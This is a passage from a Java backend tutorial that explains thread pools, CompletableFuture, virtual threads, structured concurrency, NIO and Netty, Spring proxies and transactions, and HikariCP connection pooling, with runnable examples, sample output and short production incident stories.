        Thread.sleep(100);
        System.out.println("1. submit: nothing was printed, state " + lost.state());
        try {
            lost.get();
        } catch (java.util.concurrent.ExecutionException e) {
            System.out.println("2. get: " + e.getCause());
        }
        pool.shutdown();
        System.out.println("3. ended: " + pool.awaitTermination(1, TimeUnit.SECONDS));

        AtomicInteger runs = new AtomicInteger();
        try (ScheduledExecutorService timer = Executors.newSingleThreadScheduledExecutor()) {
            timer.scheduleAtFixedRate(() -> {
                if (runs.incrementAndGet() == 3) throw new IllegalStateException("database is away");
            }, 0, 20, TimeUnit.MILLISECONDS);
            Thread.sleep(300);
        }
        System.out.println("4. timer ran " + runs.get() + " times, not 15");
    }
}
```

```
1. submit: nothing was printed, state FAILED
2. get: java.lang.IllegalStateException: nobody sees this
3. ended: true
4. timer ran 3 times, not 15
```

Two silent failures:

- **`submit` hides exceptions** in the `Future`. If nobody calls `get`, nobody knows. Use `execute` (the exception reaches the uncaught handler), or catch and log inside the task.
- **A scheduled task that throws once is cancelled for ever**, without a message. Wrap the whole body in `try` / `catch (Exception e)` and log.

What to do when the pool is full:

| Policy | Behaviour | Good for |
|---|---|---|
| `AbortPolicy` (default) | Throws `RejectedExecutionException` | HTTP: answer 503 quickly |
| `CallerRunsPolicy` | The calling thread does the work | Natural brake for a producer. Dangerous if the caller is an event loop |
| `DiscardPolicy`, `DiscardOldestPolicy` | Drops work silently | Only data that may be lost, such as samples |

**Pool that waits for itself:** a task in a pool of 4 submits a subtask to the same pool and waits for it. If 4 such tasks run at once, all threads wait for work that is behind them in the queue. This is a deadlock without any lock. Use different pools for different levels, or do not wait.

## CompletableFuture
It is a result that arrives later, plus a list of actions to run then.

| Method | Meaning |
|---|---|
| `thenApply(f)` | Transform the value |
| `thenCompose(f)` | `f` starts another future. Flattens, like `flatMap` |
| `thenCombine(other, f)` | Wait for both |
| `allOf(...)` | Wait for all. Returns no values |
| `exceptionally`, `handle` | React to an error |
| `orTimeout`, `completeOnTimeout` | Time limit (Java 9) |

```java
import java.util.List;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;

public class Offers {
    static int ask(String partner) {
        try {
            Thread.sleep(partner.equals("slow") ? 2_000 : 100);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
        if (partner.equals("broken")) throw new IllegalStateException("500");
        return partner.length() * 100;
    }

    public static void main(String[] args) {
        long start = System.nanoTime();
        ExecutorService io = Executors.newVirtualThreadPerTaskExecutor();
        List<CompletableFuture<Integer>> calls = List.of("alpha", "slow", "broken", "xy").stream()
                .map(p -> CompletableFuture.supplyAsync(() -> ask(p), io)       // own executor
                        .completeOnTimeout(-1, 300, TimeUnit.MILLISECONDS)      // limit per partner
                        .exceptionally(e -> -1))                                // a failure is an answer too
                .toList();                                                      // start all, only then wait
        List<Integer> prices = calls.stream().map(CompletableFuture::join).toList();
        System.out.println(prices + " after about "
                + Math.round((System.nanoTime() - start) / 1e8) * 100 + " ms");
        io.shutdownNow();
    }
}
```

It prints `[500, -1, -1, 200] after about 300 ms`.

The traps:

1. **No executor given**: the work goes to the common pool (see the lesson on streams).
2. **`stream().map(supplyAsync).map(join)`** in one chain: streams are lazy, so each call starts only after the one before has finished. Collect the futures into a list first, as above.
3. **Which thread runs `thenApply`?** The one that completed the future, or yours if it is already complete. A long step can block an I/O thread. `thenApplyAsync(f, pool)` decides it.
4. **A timeout does not stop the work.** After 300 ms the caller goes on, but `ask("slow")` still runs for 2 s. `cancel` does not interrupt it either. The call itself needs a timeout.
5. **Lost errors**: a chain without `join`, `handle` or `whenComplete` fails silently.
6. `join` throws `CompletionException` with the real error as its cause.

## ForkJoinPool: work stealing
It is made for work that divides itself. Each worker has its own two-ended queue. It puts and takes new subtasks at one end. If its queue is empty, it **steals** the oldest, and so largest, task from the other end of another queue.

```cells
Worker 1, takes from the right: big task, half, *quarter
Worker 2, empty: *steals the big task from the left end of worker 1
```

A `join()` inside a worker does not sleep at once. It runs other tasks meanwhile if it can. The pool is the engine of parallel streams and of the scheduler for virtual threads.

**For system design:** name each pool in your drawing with its size, its queue limit, and what happens when it is full. One pool per dependency (a **bulkhead**) stops a slow partner from taking all threads.

```real
Where: A bank app. A scheduled task in each pod refreshes exchange rates every minute. Another pool sends push messages.
Problem: On a Monday, one pod showed the rates of Friday. On Saturday the rate provider had failed once, the task threw, and the scheduler cancelled it silently. The other pods were fine.
Fix: Catch everything inside the task. Publish the age of the data as a metric, and alert when it is older than five minutes. A metric that says "last success" finds this whole class of errors.
Problem: The push pool was `newFixedThreadPool(20)`. When the provider was slow, 3 million messages waited in the unlimited queue, and all were lost when the pod ran out of memory.
Fix: A queue with a limit, and the messages in Kafka or in a table, not only in memory. The pool takes new work only when it has room.
Story: On 25 November 2020 AWS added servers to the front-end fleet of Kinesis. Each server kept one thread for every other server of the fleet, so the new capacity pushed all of them over the thread limit of the operating system. They could no longer build the map that tells where a request must go. | https://aws.amazon.com/message/11201/
```

@@lesson Virtual threads, structured concurrency and scoped values
Tomcat with 200 threads can wait for 200 database answers at once. The 201st request stands in a queue although the CPU is idle. **Virtual threads** (final in Java 21) remove this limit without changing the style of the code. The general comparison with event loops and goroutines is in the topic Concurrency. This lesson shows the mechanism in the JVM and what changed between versions.

## Mounted, unmounted
A virtual thread is a Java object with a stack in the **heap**. To run, it is **mounted** on a **carrier**, a platform thread of a special `ForkJoinPool` with as many threads as CPUs.

```seq
Virtual thread 7 -> Carrier 1: mounted, runs your code
Virtual thread 7 -> JDK socket code: read(), no data yet
JDK socket code -> Poller thread: watch this socket
Virtual thread 7 --> Heap: stack frames are copied here, unmounted
note: Carrier 1 runs other virtual threads now
Poller thread -> Scheduler: data has arrived for thread 7
Scheduler -> Carrier 3: mounted again, maybe on another carrier
```

1. Your code calls a blocking method, such as `read`, `sleep`, `lock` or `queue.take()`.
2. The JDK sees that this is a virtual thread. It registers what it waits for, and **yields**.
3. The frames of the stack are copied from the carrier to the heap, usually a few hundred bytes to some KB.
4. The carrier takes the next virtual thread that is ready.
5. When the data is there, the thread goes to the scheduler queue and is mounted again.

| | Platform thread | Virtual thread |
|---|---|---|
| Made by | Operating system | JVM |
| Memory when waiting | A stack, 1 MB reserved | The used frames, in the heap |
| Switch | Kernel | Copying frames in the JVM |
| Sensible number | Thousands | Millions |
| Taken away after a time slice | Yes, by the OS | **No**, only when it blocks |
| Pool them | Yes | **Never** |

The second-last row matters: a virtual thread that calculates for one second keeps its carrier for one second. Virtual threads make **waiting** cheap. They do not make anything faster.

## Pinning, and what Java 24 changed
**Pinned** means that a virtual thread cannot leave its carrier while it waits.

| Situation | Java 21 to 23 | 24 and 25 |
|---|---|---|
| Blocking inside `synchronized` | Pinned | **Not pinned** (JEP 491) |
| Blocking in a call from native code back to Java | Pinned | Pinned |
| Blocking inside a class initialiser | Pinned | Pinned |
| Waiting for a class initialiser that another thread runs | Pinned | Pinned. Since 26 mostly not |

A test: 200 virtual threads each sleep 100 ms inside `synchronized`, every one with its own lock.

```java
import java.util.concurrent.Executors;

public class Pinning {
    public static void main(String[] args) {
        long start = System.nanoTime();
        try (var executor = Executors.newVirtualThreadPerTaskExecutor()) {
            for (int i = 0; i < 200; i++) {
                Object lock = new Object();
                executor.submit(() -> {
                    synchronized (lock) { Thread.sleep(100); }
                    return null;
                });
            }
        }
        System.out.println("about " + Math.round((System.nanoTime() - start) / 1e7) * 10 + " ms");
    }
}
```

On JDK 25 it prints `about 130 ms`: all 200 waited at the same time. On Java 21 with 12 carriers, the same program must run in 200 / 12, so 17 rounds of 100 ms: about 1.7 s.

If you are on Java 21, replace `synchronized` around I/O by `ReentrantLock`, and update the database driver. Find the places with the JFR event `jdk.VirtualThreadPinned`, which is recorded when a thread is pinned for more than 20 ms.

## In practice
```
# Spring Boot: each request gets its own virtual thread
spring.threads.virtual.enabled=true
```

- `server.tomcat.threads.max` has no effect any more. The 200 threads were also a **protection**. Put a `Semaphore` in front of each dependency, or rely on the connection pool and give it a short timeout.
- A `ThreadLocal` that holds an expensive buffer was meant for 200 threads. With 100,000 threads there are 100,000 buffers.
- `jstack` does not show them. Use `jcmd <pid> Thread.dump_to_file -format=json threads.json`.
- For pure calculation, keep a fixed pool with as many threads as CPUs.

## Structured concurrency
With an `ExecutorService`, a subtask can outlive the request that started it. If one fails, the others go on for nothing. **Structured concurrency** ties them to a block: when the block ends, all subtasks are finished or cancelled.

Its state in December 2026: a **preview** from Java 21 to 27, with an API that changed several times. JEP 543 makes it final in Java 28, planned for March 2027. This version is for Java 25 and needs `--enable-preview`:

```java
import java.time.Duration;
import java.util.concurrent.StructuredTaskScope;
import java.util.concurrent.StructuredTaskScope.Subtask;

public class Page {
    static String user() throws InterruptedException { Thread.sleep(100); return "Asha"; }

    static int orders(boolean broken) throws InterruptedException {
        Thread.sleep(50);
        if (broken) throw new IllegalStateException("orders are down");
        return 3;
    }

    static String load(boolean broken) throws InterruptedException {
        try (var scope = StructuredTaskScope.open()) {               // default: all must succeed
            Subtask<String> user = scope.fork(() -> user());         // each fork is a virtual thread
            Subtask<Integer> orders = scope.fork(() -> orders(broken));
            scope.join();                                            // waits, or throws if one failed
            return user.get() + " has " + orders.get() + " orders";
        }                                                            // nothing runs after this line
    }

    public static void main(String[] args) throws InterruptedException {
        System.out.println(load(false));
        long start = System.nanoTime();
        try {
            load(true);
        } catch (StructuredTaskScope.FailedException e) {            // the name in Java 25
            System.out.println(e.getCause().getMessage() + ", after about "
                    + Math.round((System.nanoTime() - start) / 1e7) * 10 + " ms");
        }
    }
}
```

```timeline
unit ms
load: 0-50 waits in join; 50-55! throws
user: 0-50 sleeps; 50-55! interrupted, not needed any more
orders: 0-50! fails
```

The output on JDK 25:

```
Asha has 3 orders
orders are down, after about 60 ms
```

The failing call ended after about 50 ms, not after 100. The other subtask was interrupted, and `load` never leaves a thread behind.

## ThreadLocal and scoped values
Request data such as the user or a trace ID is needed deep in the code, and nobody wants to pass it through twenty methods. `ThreadLocal` does that, with the leaks shown in the lesson on memory leaks. **Scoped values** (final in Java 25) do it safely:

```java
public class Scoped {
    static final ScopedValue<String> USER = ScopedValue.newInstance();

    static void audit(String action) {                  // deep in the code
        System.out.println(action + " by " + (USER.isBound() ? USER.get() : "nobody"));
    }

    public static void main(String[] args) {
        ScopedValue.where(USER, "asha").run(() -> {
            audit("pay");
            ScopedValue.where(USER, "system").run(() -> audit("send receipt"));
            audit("log out");
        });
        audit("clean up");
    }
}
```

```
pay by asha
send receipt by system
log out by asha
clean up by nobody
```

| | `ThreadLocal` | `ScopedValue` |
|---|---|---|
| Can be changed | At any time, by anyone who has it | No. Only bound again for an inner block |
| Ends | When somebody calls `remove()` | When the block ends, always |
| For subtasks | `InheritableThreadLocal` copies | Shared without a copy, inside a structured scope |

**For system design:** "one virtual thread per request, a semaphore per dependency, a deadline for the whole request" is a complete and simple answer for a service that mostly waits. Say that memory and downstream services are now the limit, not threads. With 10,000 requests at once and 100 KB each, you need about 1 GB of heap.

**Go** has had this model from the start, and also interrupts goroutines that calculate too long. **Python**'s `asyncio.TaskGroup` is structured concurrency too, but needs `async` in each function.

```real
Where: An aggregator service on Java 21 that calls six other services per request. It moved from 400 platform threads to virtual threads.
Problem: The service handled three times the traffic, and then the inventory database refused connections. Before, the pool of 400 threads had limited the calls without anybody planning it.
Fix: A `Semaphore(50)` around the inventory client with `tryAcquire(200 ms)`. If it fails, the page shows "stock unknown" and does not wait.
Problem: Under load, all requests stopped while the CPU was idle. A logging library wrote to a socket inside `synchronized`, and all carriers were pinned.
Fix: Move to Java 25. On Java 21, the change is an asynchronous logger or a newer version of the library with `ReentrantLock`.
Story: Netflix saw services on Java 21, Spring Boot 3 and embedded Tomcat stop answering while the JVM was still alive. Sockets stayed in the closeWait state, and thousands of virtual threads had been created but never ran. Virtual threads that waited for a lock inside `synchronized` had pinned all available OS threads. | https://www.infoq.com/news/2024/08/netflix-performance-case-study
```

@@lesson Input and output: streams, buffers, selectors, Netty and zero copy
Your code spends most of its life waiting for a disk or a socket. Java has three generations of tools for that. How the kernel does it, with `epoll` and the event loop, is in the topic Concurrency. Here is the Java side.

| API | Since | Style | Today |
|---|---|---|---|
| `java.io` streams | 1.0 | Blocking, byte by byte or in blocks | Files, and sockets with virtual threads |
| `java.nio` channels, buffers, `Selector` | 1.4 | One thread for many sockets | Inside Netty, Tomcat, Kafka |
| `java.nio.file` (`Path`, `Files`) | 7 | Modern file access | The normal choice for files |
| `AsynchronousSocketChannel` | 7 | Callbacks | Rare |

## Streams: one system call can carry 1 byte or 8 KB
Streams are wrapped around each other, each adding one ability (the Decorator pattern):

```flow
file on disk > FileInputStream: raw bytes > BufferedInputStream: 8 KB at a time > InputStreamReader: bytes to characters > BufferedReader: lines
```

`FileInputStream.read()` for one byte is **one system call**. The buffered version asks the kernel once for 8,192 bytes and answers the next 8,191 calls from memory. This program reads the same 4 MB both ways:

```java
import java.io.BufferedInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.file.Files;
import java.nio.file.Path;

public class Buffered {
    static long count(InputStream in) throws IOException {
        try (in) {
            long n = 0;
            while (in.read() != -1) n++;
            return n;
        }
    }

    public static void main(String[] args) throws IOException {
        Path file = Files.createTempFile("demo", ".bin");
        Files.write(file, new byte[4 * 1024 * 1024]);
        long a = System.nanoTime();
        long n = count(new java.io.FileInputStream(file.toFile()));
        long b = System.nanoTime();
        long m = count(new BufferedInputStream(new java.io.FileInputStream(file.toFile())));
        long c = System.nanoTime();
        System.out.println(n + " bytes, plain " + (b - a) / 1_000_000 + " ms, buffered " + (c - b) / 1_000_000 + " ms, " + (n == m));
        Files.delete(file);
    }
}
```

On a Windows laptop with JDK 25: **19,261 ms** plain and **181 ms** buffered. That is about 4.6 microseconds for each system call, four million times. On Linux a system call is cheaper, often below one microsecond, but the ratio is still large.

Two more rules. Always name the character set: `new String(bytes, StandardCharsets.UTF_8)`. Since Java 18 the default is UTF-8 everywhere, before that it depended on the machine. And one `read(buffer)` may return **fewer** bytes than you asked for. Loop, or use `readAllBytes` and `readNBytes`.

## ByteBuffer: one array, three numbers
A `ByteBuffer` is a block of memory with `position`, `limit` and `capacity`. You write, `flip`, and then read:

```cells
After put of 3 bytes, position 3, limit 8: a, b, c, *_, _, _, _, _
After flip, position 0, limit 3: *a, b, c, |, _, _, _, _
After get of 2 bytes, position 2, limit 3: a, b, *c, |, _, _, _, _
After compact, position 1, limit 8: c, *_, _, _, _, _, _, _
```

Forgetting `flip()` is the classic bug: you read the empty rest. `compact()` keeps bytes that were not read yet and prepares for writing again.

| | Heap buffer | Direct buffer |
|---|---|---|
| Created with | `ByteBuffer.allocate(n)` | `ByteBuffer.allocateDirect(n)` |
| Memory | `byte[]` in the heap | Outside the heap |
| For socket or file | Copied to a direct buffer first, because the GC may move the array | Handed to the kernel directly |
| Creating it | Cheap | Expensive, so keep and reuse |
| Freed | By the GC | When the small Java object is collected, so perhaps late |

## Selector: one thread, many sockets
A `Selector` is Java's view of `epoll` on Linux. A complete echo server for any number of connections, with one thread, tested with a small client:

```java
import java.io.IOException;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.ByteBuffer;
import java.nio.channels.SelectionKey;
import java.nio.channels.Selector;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.Iterator;

public class Echo {
    static void serve(Selector selector, ServerSocketChannel server) throws IOException {
        while (true) {
            selector.select();                                  // sleeps until something is ready
            Iterator<SelectionKey> it = selector.selectedKeys().iterator();
            while (it.hasNext()) {
                SelectionKey key = it.next();
                it.remove();                                    // forget this and the loop spins
                if (!key.isValid()) continue;
                if (key.isAcceptable()) {
                    SocketChannel client = server.accept();
                    if (client == null) continue;
                    client.configureBlocking(false);
                    client.register(selector, SelectionKey.OP_READ, ByteBuffer.allocate(1024));
                    continue;
                }
                SocketChannel client = (SocketChannel) key.channel();
                ByteBuffer buffer = (ByteBuffer) key.attachment();
                try {
                    if (key.isReadable() && client.read(buffer) == -1) { client.close(); continue; }
                    buffer.flip();
                    client.write(buffer);                       // may write only a part
                    boolean more = buffer.hasRemaining();
                    buffer.compact();
                    key.interestOps(more ? SelectionKey.OP_WRITE : SelectionKey.OP_READ);
                } catch (IOException e) {
                    client.close();                             // this client only, not the server
                }
            }
        }
    }

    public static void main(String[] args) throws Exception {
        Selector selector = Selector.open();
        ServerSocketChannel server = ServerSocketChannel.open().bind(new InetSocketAddress("localhost", 0));
        server.configureBlocking(false);
        server.register(selector, SelectionKey.OP_ACCEPT);
        int port = ((InetSocketAddress) server.getLocalAddress()).getPort();
        Thread.ofPlatform().daemon().start(() -> {
            try { serve(selector, server); } catch (IOException e) { e.printStackTrace(); }
        });
        for (String text : new String[] {"hello", "second client"}) {
            try (Socket s = new Socket("localhost", port)) {
                s.getOutputStream().write(text.getBytes());
                System.out.println(new String(s.getInputStream().readNBytes(text.length())));
            }
        }
    }
}
```

Look at what the code must handle by hand: partial reads, partial writes, one state object per connection, errors per client. Adding TLS and HTTP to this by yourself is not realistic. That is why Netty exists.

## Netty: the model under many Java servers
gRPC, Spring WebFlux, Elasticsearch and many drivers use **Netty**.

```graph
node Clients 0 1 user
node Boss loop 1 0
node Worker loop 1 2 0
node Worker loop 2 2 1
node Business pool 3 1
Clients -> Boss loop: new connection
Boss loop -> Worker loop 1: gives it a channel
Boss loop -> Worker loop 2: gives it a channel
Worker loop 2 -> Business pool: work that blocks
```

- One **event loop** is one thread with one selector. A connection belongs to the **same** loop for its whole life. So handlers need no locks for their own state.
- Each connection has a **pipeline** of handlers: TLS, HTTP decoder, your code, encoder.
- **Never block an event loop.** One JDBC call of 200 ms stops all other connections of this loop for 200 ms. Move such work to another pool.
- `ByteBuf` memory is pooled and **counted by hand**. You must call `release()`. If not, direct memory leaks although the heap looks healthy. Netty can report it with `-Dio.netty.leakDetection.level=paranoid` in tests.

Tomcat, the default server of Spring Boot, is a mixture: a few threads use selectors to watch idle connections. A worker thread, or a virtual one, handles the request in blocking style.

## Zero copy
Sending a file the simple way copies the data four times:

```flow
disk > page cache (kernel) > your byte array > socket buffer (kernel) > network card
```

```flow
disk > page cache (kernel) > network card
```

The second line is `FileChannel.transferTo(position, count, socket)`. On Linux it uses `sendfile`, and the bytes never enter your process. It works only if you do not have to look at the data, so with TLS in Java it does not help. `transferTo` may also send less than asked: use its return value in a loop.

`FileChannel.map` puts a file into the address space. Reads are then page faults and not system calls. It suits large files with random access. The dangers: the memory is outside the heap and counts for the container, and a disk error comes as `InternalError` in the middle of normal code.

**For system design:** large files should not go through your Java service at all. Hand out a pre-signed URL for object storage. For 50,000 open connections, choose a server on event loops or virtual threads, and calculate the memory: 50,000 × 20 KB of buffers and state is 1 GB.

**C** offers the same system calls directly. **Python**'s `asyncio` has the same loop, with one thread for the whole process.

```real
Where: An image service that sends thumbnails, built on Netty, and an import job that reads large CSV files.
Problem: After a "small" change, a handler looked up the image owner in the database. The median stayed fine, but p99 went from 15 ms to 700 ms for all users, even for images that needed no lookup. All connections on the same loop waited.
Fix: Run the lookup in a separate executor, or use an asynchronous driver. BlockHound, a test tool, throws an exception when a blocking call runs on an event loop.
Problem: The import job needed about eight minutes instead of one, and `strace -c` showed 500 million `read` calls of one byte each. Somebody had removed the buffered stream in a refactoring.
Fix: Put `BufferedInputStream` or `Files.newBufferedReader` back. The run time fell back to about one minute, without any other change.
```

@@lesson Spring from the inside: beans, proxies, transactions, one request
Spring is a **container**: it creates your objects, connects them and wraps some of them in proxies. Nearly every "Spring magic" bug is one of three things: the object was not created by Spring, the call did not go through the proxy, or a singleton holds state.

This lesson uses Spring Boot 4.2 (December 2026). It needs Java 17 or later.

## What happens at the start
```flow
main > read configuration > find bean definitions: component scan and auto-configuration > create singletons in dependency order > start Tomcat > ready
```

**Auto-configuration** is a long list of classes with conditions: "if `HikariCP` is on the class path and nobody has defined a `DataSource`, create one". Start with `--debug` to see which conditions matched. `@ConditionalOnMissingBean` is why your own bean replaces the default.

The life of one singleton bean:

1. The constructor runs. With **constructor injection**, all dependencies are there, and fields can be `final`.
2. Remaining `@Autowired` fields and setters are filled.
3. `@PostConstruct` methods run.
4. **Post-processors** may replace the bean with a **proxy** around it.
5. The bean is used until the shutdown.
6. `@PreDestroy` methods run, in the reverse order of creation.

Step 4 comes after step 3. So `@Transactional` does not work inside `@PostConstruct`: the proxy does not exist yet. For work after the start, use `ApplicationReadyEvent`.

| Scope | Instances | Note |
|---|---|---|
| `singleton` (default) | One per container | **Shared by all request threads. No changing fields** |
| `prototype` | One for each request to the container | `@PreDestroy` is not called |
| `request`, `session` | One per HTTP request or session | Injected into singletons through a proxy |

A **prototype inside a singleton** is created once, together with the singleton. To get a new one each time, inject `ObjectProvider<T>` and call `getObject()`.

Two beans that need each other **in the constructor** can never be created: neither can be first. With field or setter injection, Spring used to solve the circle by handing out a half-finished bean. Since Spring Boot 2.6 this is off by default too, and the start fails. The cure is a third class that both use, not `@Lazy`.

## The proxy, and why this.method() skips it
`@Transactional`, `@Async`, `@Cacheable`, `@Retryable` and method security all work in the same way. The container hands out a proxy, and the proxy does something before and after your method.

You can build it with the JDK alone. This is the same mechanism in 30 lines:

```java
import java.lang.annotation.Retention;
import java.lang.annotation.RetentionPolicy;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Proxy;

public class MiniTx {
    @Retention(RetentionPolicy.RUNTIME) @interface Tx {}

    interface Orders {
        @Tx void place();
        void importAll();
    }

    static class OrderService implements Orders {
        public void place() { System.out.println("   INSERT order"); }
        public void importAll() {
            System.out.println("   importing");
            this.place();                       // a call inside the object
        }
    }

    static Orders wrap(Orders target) {
        return (Orders) Proxy.newProxyInstance(MiniTx.class.getClassLoader(), new Class<?>[] {Orders.class},
                (proxy, method, args) -> {
                    boolean tx = method.isAnnotationPresent(Tx.class);
                    if (tx) System.out.println("BEGIN");
                    try {
                        Object result = method.invoke(target, args);
                        if (tx) System.out.println("COMMIT");
                        return result;
                    } catch (InvocationTargetException e) {
                        if (tx) System.out.println("ROLLBACK");
                        throw e.getCause();
                    }
                });
    }

    public static void main(String[] args) {
        Orders orders = wrap(new OrderService());
        System.out.println("--- place()");
        orders.place();
        System.out.println("--- importAll()");
        orders.importAll();
    }
}
```

```
--- place()
BEGIN
   INSERT order
COMMIT
--- importAll()
   importing
   INSERT order
```

In the second case there is no `BEGIN`. The proxy saw only `importAll`, which has no annotation. The inner call went directly to the object. This is **self-invocation**.

```seq
Controller -> Proxy: importAll()
Proxy -> Service: importAll(), no annotation
Service -> Same object: this.place()
note: The proxy never sees this call, so no transaction
```

What to do: put `place` in another bean (best), or open the transaction by hand with `TransactionTemplate`. The same rule has more consequences:

- `private` methods cannot be intercepted, and neither can `final` ones.
- An object made with `new` has no proxy at all.
- Spring Boot creates **subclass proxies** (CGLIB) by default, so interfaces are not needed. Plain Spring Framework uses a JDK proxy, as above, when the class has an interface.

## Transactions
`@Transactional` takes a connection from the pool, switches `autoCommit` off, binds the connection to the thread, calls your method, and commits or rolls back.

| Trap | What happens |
|---|---|
| A **checked** exception | The transaction **commits**. Only `RuntimeException` and `Error` roll back by default. Use `rollbackFor = Exception.class` |
| Exception caught inside the method | The proxy sees success and commits |
| A new thread or `@Async` inside | Has no transaction, because it is bound to the thread |
| HTTP call inside | The database connection is held for the whole call |
| `readOnly = true` | Hibernate skips the check for changes. The driver may send the query to a replica. It is no security feature |

**Propagation** says what happens when a transaction already exists:

| Setting | With a transaction | Without | Use |
|---|---|---|---|
| `REQUIRED` (default) | Join it | Start one | Nearly everything |
| `REQUIRES_NEW` | Pause it, start a second one | Start one | Audit log that must survive a rollback |
| `NESTED` | Set a savepoint | Start one | Try a part and undo only this part (JDBC) |
| `SUPPORTS` | Join it | Run without | Reads |
| `MANDATORY` | Join it | Exception | "Never call me alone" |
| `NOT_SUPPORTED` | Pause it | Run without | Slow work outside the transaction |
| `NEVER` | Exception | Run without | Tests of a rule |

**`UnexpectedRollbackException`.** An inner `REQUIRED` method throws, the outer one catches it and goes on. But there is only one real transaction, and it is already marked "rollback only". The commit at the end fails with this exception. It protects you from believing that the data was saved.

**`REQUIRES_NEW` needs a second connection** while the first waits. With a pool of 10 and 10 threads that each hold one and ask for another, all wait: a deadlock in the pool. The next lesson has the formula.

## One request through Spring Boot
```layers
Tomcat connector | accepts the connection, up to 8,192 at once (server.tomcat.max-connections), then 100 in the queue of the OS
Worker thread | one of up to 200 (server.tomcat.threads.max), or a virtual thread
Filter chain | trace ID, security, CORS. Works on raw HTTP
DispatcherServlet | finds the controller method for this path
Interceptors, argument resolvers | JSON to object, @Valid
Controller | HTTP in and out, no business rules
Service (through its proxy) | rules, transaction
Repository | SQL through Hibernate or JDBC, connection from HikariCP
Database | the real work, usually most of the time
```

On the way back, the object becomes JSON. If a method throws, `@RestControllerAdvice` turns the exception into a status and a body.

Little's law connects the layers: busy threads = requests per second × seconds for each request. At 500 requests per second and 80 ms each, 40 threads are busy. If the database becomes slow and a request takes 1 s, 500 threads are needed. Only 200 exist, so 300 requests per second pile up, although the CPU sleeps.

## Configuration
Later sources win: `application.yml` in the jar, then `application-prod.yml`, then environment variables, then command-line arguments. `SPRING_DATASOURCE_URL` sets `spring.datasource.url`. Bind groups of settings to a record with `@ConfigurationProperties` and `@Validated`. The service then refuses to start with a wrong value, and that is better than failing at night.

Spring must be told to look for such classes, for example with `@ConfigurationPropertiesScan` on the main class. This one needs Spring and was not compiled here:

```java
// Spring: all settings of one client in one checked, immutable object
import jakarta.validation.constraints.Max;
import jakarta.validation.constraints.Min;
import jakarta.validation.constraints.NotBlank;
import java.time.Duration;
import org.springframework.boot.context.properties.ConfigurationProperties;
import org.springframework.validation.annotation.Validated;

@Validated
@ConfigurationProperties("shop.payment")
public record PaymentSettings(@NotBlank String url, Duration timeout, @Min(1) @Max(100) int maxParallel) {}
```

**Python**'s FastAPI passes dependencies per function call, without a container or proxies. **Go** connects objects by hand in `main`. There is less magic, and more code to write.

```real
Where: The order service of a shop: Spring Boot, PostgreSQL, one payment provider.
Problem: An import saved 5,000 orders in a loop. After an error at row 3,000, the first 2,999 stayed in the database. The annotated method was called with `this.importRow()`, so each row was committed alone.
Fix: Move the transactional method to its own bean. Add an integration test that throws in the middle and counts the rows afterwards. A unit test with mocks cannot find this.
Problem: Under load, some customers got the delivery address of others. A singleton service stored the current order in a field between two method calls.
Fix: Pass data as parameters. Make all fields of Spring beans `final`, and let a static check reject others.
Problem: The payment call was inside `@Transactional`. When the provider needed 5 s, all 10 database connections waited, and even the health check of the pod failed.
Fix: Save the order as PENDING and commit. Then call the provider without a transaction, and save the result in a second, short one. See the lesson on idempotency in API Design for the retry.
```

@@lesson The database side: connection pool, JPA, Hibernate, clean shutdown
In most services, the database is where the time goes and where the outages start. Between your code and the database stand two things you must understand: the **connection pool** and the **persistence context**.

## HikariCP: what happens in getConnection
Opening a PostgreSQL connection costs a TCP handshake, TLS, a login and a new process on the server: some 5 to 50 ms. So connections are opened once and lent out.

1. **Hit:** a free connection exists. You get it in about a microsecond. If it was idle for a moment, the pool first checks that it is alive.
2. **Miss, pool not full:** a new connection is opened, and you wait.
3. **Miss, pool full:** you wait up to `connectionTimeout`, **30 seconds** by default. Then: `Connection is not available, request timed out after 30000ms`.
4. `close()` does not close. It gives the connection back.

| Setting | Default | Advice |
|---|---|---|
| `maximumPoolSize` | 10 | Calculate and measure. More is rarely better |
| `minimumIdle` | Same as the maximum | Leave it: a fixed pool has no slow start at a peak |
| `connectionTimeout` | 30 s | 1 to 3 s. After 30 s no user is waiting any more |
| `maxLifetime` | 30 min | Some seconds shorter than the limit of the database or firewall |
| `leakDetectionThreshold` | Off | 20 s in tests. It logs who did not return a connection |

### How many?
**Little's law:** connections in use = requests per second × seconds each one holds the connection.

```
300 requests/s x 0.020 s =  6 connections in use, a pool of 10 is enough
300 requests/s x 0.200 s = 60 connections, for example because of an HTTP call in the transaction
```

So the first cure for a full pool is **holding connections for a shorter time**.

**The other side** is what the database can do. The HikariCP documentation quotes a starting point from the PostgreSQL project: `cores x 2 + number of disks`. For a server with 8 cores and one disk, this is 17 **for all pods together**. With 20 pods of 10, up to 200 connections compete for 8 cores. A pooler such as PgBouncer between them solves it.

**No deadlock in the pool:** if one thread needs several connections at once, for example through `REQUIRES_NEW`, you need at least `threads x (connections per thread - 1) + 1`. For 8 threads with 2 connections each: 8 × 1 + 1 = 9.

```timeline
unit ms
Request 1: 0-5 gets a connection; 5-25 query; 25-90! calls a slow HTTP service, holds the connection; 90-95 commit
Request 11: 5-95! waits for a connection; 95-115 query
```

## The persistence context: a cache per transaction
**JPA** is the specification, **Hibernate** the usual implementation, and Spring Data writes the repositories. In the centre is the `EntityManager` with its **persistence context**: a map from (class, ID) to object. It is also called the **first-level cache**.

```graph
node find(Order, 7) 0 0
node First level (transaction) 1 0
node Second level (shared) 2 0
node Database 2 1 store
find(Order, 7) -> First level (transaction): hit: same object
First level (transaction) -> Second level (shared): miss
Second level (shared) -> Database: miss
```

| | First level | Second level |
|---|---|---|
| Lives for | One transaction | The process, or a shared cache |
| Switch on | Always there | A cache provider and `@Cacheable` on the entity |
| Holds | The entity objects | Only the field values |
| Hit | The **same** Java object, no SQL | A new object is built, no SQL |
| Good for | Everything | Data that is read often and rarely changed, such as countries |
| Danger | Grows without end in a batch | Old data, when another program writes to the table |

The states of an entity:

```graph
node transient 0 0
node managed 1 0
node detached 2 0
node removed 1 1
transient -> managed: persist
managed -> detached: transaction ends
detached -> managed: merge
managed -> removed: remove
```

